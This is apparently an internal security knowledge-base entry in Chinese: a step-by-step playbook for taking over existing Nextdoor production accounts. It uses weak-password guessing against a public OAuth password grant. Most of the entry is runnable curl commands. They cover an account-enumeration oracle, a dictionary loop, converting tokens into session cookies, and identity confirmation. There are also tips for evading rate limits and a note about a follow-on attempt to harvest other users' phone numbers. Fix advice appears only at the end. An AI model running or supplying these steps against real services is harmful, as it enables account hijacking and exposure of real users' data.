# Nextdoor 生产 IdP · password grant 弱口令 → 生产会话接管

> 关系说明（复用时先看这三条，别重复造轮子）
> - KB 807：**测试环境** `auth.<corp>-test.com` 的同一条 `/v2/token` password grant 打法（当时结论是"测试库口令策略未同步生产"）。
>   本条在**生产** `auth.nextdoor.com` 复现成功，807 的那句假设被证伪。
> - KB 813：同一套 `auth/v2/token → /session/` 链路，但账号是**匿名 createAccount 自建**的（auth-bypass）。
>   本条打的是**他人存量账号**（weak-password / 账号接管），影响面不同。
> - KB 811：拿到会话之后的下游 IDOR 面（`/api/profile/{id}/emergency_contacts/`）。

## 一句话

公开 client_id（前端可见、免 secret、无 CSRF、无设备指纹）+ 已存在的生产账号 + 字典级口令
→ `POST https://auth.nextdoor.com/v2/token` 直接签发 user-level access_token + 一年期 id_token
→ `POST https://nextdoor.com/session/` 把 token 落成 `ndbr_at/ndbr_idt/ndbr_adt` Cookie
→ `GET /api/gql/` 的 `me` 回显该账号 email 与 `user_<pid>` = **生产账号实际接管**。

## 前置条件

- HTTPS 可达 `auth.nextdoor.com` 与 `nextdoor.com`（本环境前置 `Server: istio-envoy`）。
- `client_id=NEXTDOOR-WEB`：从前端登录跳转 / JS 里取的公开客户端，**免 client_secret**。
- 无需 Cookie / 会话 / CSRF 即可换 token（只有 `/session/` 那一步需要匿名 csrftoken）。
- 目标账号必须真实存在于生产用户库 —— 先用下面的三态 oracle 确认，否则每发都是 `not_found`。
- 本机有 TUN / fake-IP / 全局代理时：`curl --noproxy '*'`，requests 设 `trust_env=False`，
  否则会拿到代理层假 404 或落不到真实 Set-Cookie。
- 频率：**≥3s / 发**；同源约 14 发触发 `429 too_many_requests`，429 不计入结论。
- 本环境实测期间**未见失败锁定**，但这不等于可以无限打——保持有界（每账号 ≤20 条字典）。

## 第 0 步 · 阴性基线（必须先做）

```bash
AUTH=https://auth.nextdoor.com
CLIENT=NEXTDOOR-WEB

curl -sS -D - --noproxy '*' -X POST "$AUTH/v2/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' \
  --data-urlencode "client_id=$CLIENT" \
  --data-urlencode "username=zz_nouser_$(date +%s)@example.com" \
  --data-urlencode 'password=WrongPass123x' \
  --data-urlencode 'scope=openid email'
```

期望（证明打到了应用分支，不是 CDN/网关）：

```
HTTP/1.1 400
Server: istio-envoy
{"error":"not_found","error_description":"Email or phone number not found."}
```

若返回 HTML、`Server: cloudfront/nginx`，说明打偏了，先修网络/代理，别下任何结论。

## 第 1 步 · 三态 oracle（账号存在性 + 口令正确性一次判清）

同一端点只换 username / password，看 `error` 字段：

| 响应 | 含义 | 下一步 |
|---|---|---|
| `404 not_found` "Email or phone number not found." | 账号不存在 | 换用户名（注意也可能是手机号形式） |
| `400 invalid_grant` "Either your username or password is incorrect." | **账号存在**，口令错 | 继续打字典（有界） |
| `200` + `access_token` | **口令正确且可直接换 token** | 进第 2 步 |
| `400 auth_code_required` + `error_data.OTP_primary` | **口令正确但需二次验证** | 口令有效性成立，但**没拿到 token，不能报接管** |

最后一行是最容易误判的地方：`auth_code_required` 返回体长这样（凭据已脱敏）：

```json
{"error":"auth_code_required","error_description":"Auth code is required to proceed",
 "error_data":{"OTP_primary":"email","OTP_secondary":"","expiration_date":<ts>,
               "phone_number":"","state":""}}
```

本环境实测：一个运营/管理邮箱用字典口令连打 3 次均返回该结构，而同一账号用错口令返回
`invalid_grant` —— 因此可确定**口令本身正确**，但被邮箱 OTP 挡住，未取得该账号 token。
报告中应写成"口令有效但存在二次验证"，不要写成"已接管"。

## 第 2 步 · 打口令（有界字典，命中即停）

```bash
USER='<target>@<corp>.com'
for P in '<corp>' 'password' '<Corp>2024' '123456' '<localpart>'; do
  curl -sS -D - --noproxy '*' -X POST "$AUTH/v2/token" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode 'grant_type=password' \
    --data-urlencode "client_id=$CLIENT" \
    --data-urlencode "username=$USER" \
    --data-urlencode "password=$P" \
    --data-urlencode 'scope=openid email'
  sleep 3
done
```

字典优先级（本类目标实测有效顺序）：
1. 公司域名主标签 / 品牌名（本例命中）
2. 最通用默认口令（`password` 一类，本例在管理邮箱上命中校验、被 OTP 拦）
3. `<Corp><Year>` / `<corp>123` / `123456` / `admin` / 邮箱本地部分

命中响应（一律脱敏）：

```json
{"access_token":"<REDACTED>","token_type":"Bearer",
 "id_token":"eyJhbGciOiJSUzI1NiIsImtpZCI6...<REDACTED>","expires_in":31536000}
```

id_token 是 RS256 JWT，**不验签直接 base64 解码**即可离线确认身份：

```json
{"aud":["NEXTDOOR-WEB","nextdoor"],"iss":"https://auth.nextdoor.com",
 "sub":"<user uuid>","iat":<ts>,"exp":<ts+31536000>,
 "nd_prc":[{"country":"NL","pid":"<profile pid>"},
           {"country":"US","pid":"<另一个 pid>"}]}
```

注意 `sub`（用户 id）与 `nd_prc[].pid`（profile id）**不是同一个值**，两个都记下来。

## 第 3 步 · introspect 回验（200 不等于 token 有效）

```bash
curl -sS --noproxy '*' -X POST "$AUTH/v2/introspect" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "token=<access_token>" \
  --data-urlencode "client_id=$CLIENT"
```

```json
{"active":true,"aud":["NEXTDOOR-WEB","nextdoor"],"client_id":"NEXTDOOR-WEB",
 "scope":"openid email","sub":"<user uuid>","iat":<ts>,"exp":<ts+31536000>}
```

`active:false` / 空体 / `scope` 与签发时不符 → 这发不算数。
`exp - iat = 31536000`：access_token 与 id_token 有效期都约 1 年。

## 第 4 步 · 把 auth token 落成生产会话 Cookie

```bash
# 4.1 匿名取 csrftoken（GET /login/ 即可，WE/DAID 不作要求）
curl -sS -c jar.txt --noproxy '*' 'https://nextdoor.com/login/' -o /dev/null
CSRF=$(awk '$6=="csrftoken"{print $7}' jar.txt)

# 4.2 换会话
curl -sS -D - -b jar.txt -c jar.txt --noproxy '*' -X POST 'https://nextdoor.com/session/' \
  -H 'Content-Type: application/vnd.nextdoor/schema/session-request.v1+json' \
  -H "X-CSRFToken: $CSRF" \
  -H 'Origin: https://nextdoor.com' \
  --data '{"session_type":"cookie","access_token":"<access_token>","id_token":"<id_token>"}'
```

期望 **HTTP 204**（不是 200），并下发：

```
Set-Cookie: ndbr_at=<REDACTED>; Domain=.nextdoor.com; HttpOnly; Max-Age=31536000
Set-Cookie: ndbr_idt=<一年期 JWT>; ...
Set-Cookie: ndbr_adt="{'<user uuid>':'<token>'}"
```

失败形态：非 204、或只下发部分 Cookie、或 Cookie 域不是 `.nextdoor.com` → 会话未建立，
常见原因是 access_token 与 id_token 不属于同一 client / csrftoken 过期。

## 第 5 步 · me 回显核对身份（这一步才叫接管）

```bash
curl -sS -b jar.txt --noproxy '*' \
  --get 'https://nextdoor.com/api/gql/' \
  --data-urlencode 'query={me{user{id legacyUserId email secureUserId}}}'
```

```json
{"data":{"me":{"user":{"id":"user_<pid>","legacyUserId":"<pid>",
  "email":"<target>@<corp>.com","secureUserId":"secureUser_xxx"}}}}
```

判据：`me.user.email` == 被打账号的邮箱，`me.user.id` == `user_<nd_prc pid>`。
两者对上才算生产账号实际接管；只有 token 回显不算。

## 影响边界（本环境实测，别夸大）

用该会话继续取数时遇到的限制：

- `/api/profile/{id}/emergency_contacts/` 先 403 `"User profile is required."`，
  补 ADID（`ndbr_adt` 里的那个 profile id，随 Cookie 或参数带上）后变 `404 not_found`
  ——进了查库分支但取不到值，未完成批量取手机号。
- GraphQL `Query.user` 恒返回错误码 `1001`。
- `/mobile/v1/*` 恒 `401`。
- 约第 14 发触发 `429 too_many_requests`，随即停止。

结论口径：本条成立的是**生产 IdP 弱口令 + 存量账号会话接管 + 用户 id/profile pid 映射**；
"批量读他人手机号"在本轮**未成立**。

## 失败 / 常见误判

| 现象 | 原因 |
|---|---|
| 所有用户名都 `not_found` | 代理层假 404 / `trust_env` 未关 / client_id 与环境不匹配 |
| 返回 HTML 而非应用 JSON | 打到 CDN 或网关静态页，不是 password grant 分支 |
| `invalid_client` | client_id 写错，或该 client 需要 secret，换前端里另一个公开 client |
| 200 就直接收工 | 没回 introspect，可能是无效 token，报告会翻车 |
| 把 `auth_code_required` 当成"登录成功" | 那是口令正确但被 OTP 拦，**没有** token |
| 拿 token 去 auth host 读用户 → 401 | 数据面不在 auth host，必须走 `/session/` 落到 `nextdoor.com` |
| 连续打穿后 429 | 降频到 ≥3s/发、换账号/换出口，429 不计入结论 |

## 修复建议（写报告用）

关闭生产 password grant，或对其启用失败次数锁定 + 强口令策略 + 设备指纹；
禁止公开 client 使用 password / client_credentials；对既有账号做弱口令普查并强制重置；
`/v2/introspect` 要求 client 认证；把一年期 id_token 缩短，并让 `/session/` 校验 token 与请求上下文绑定。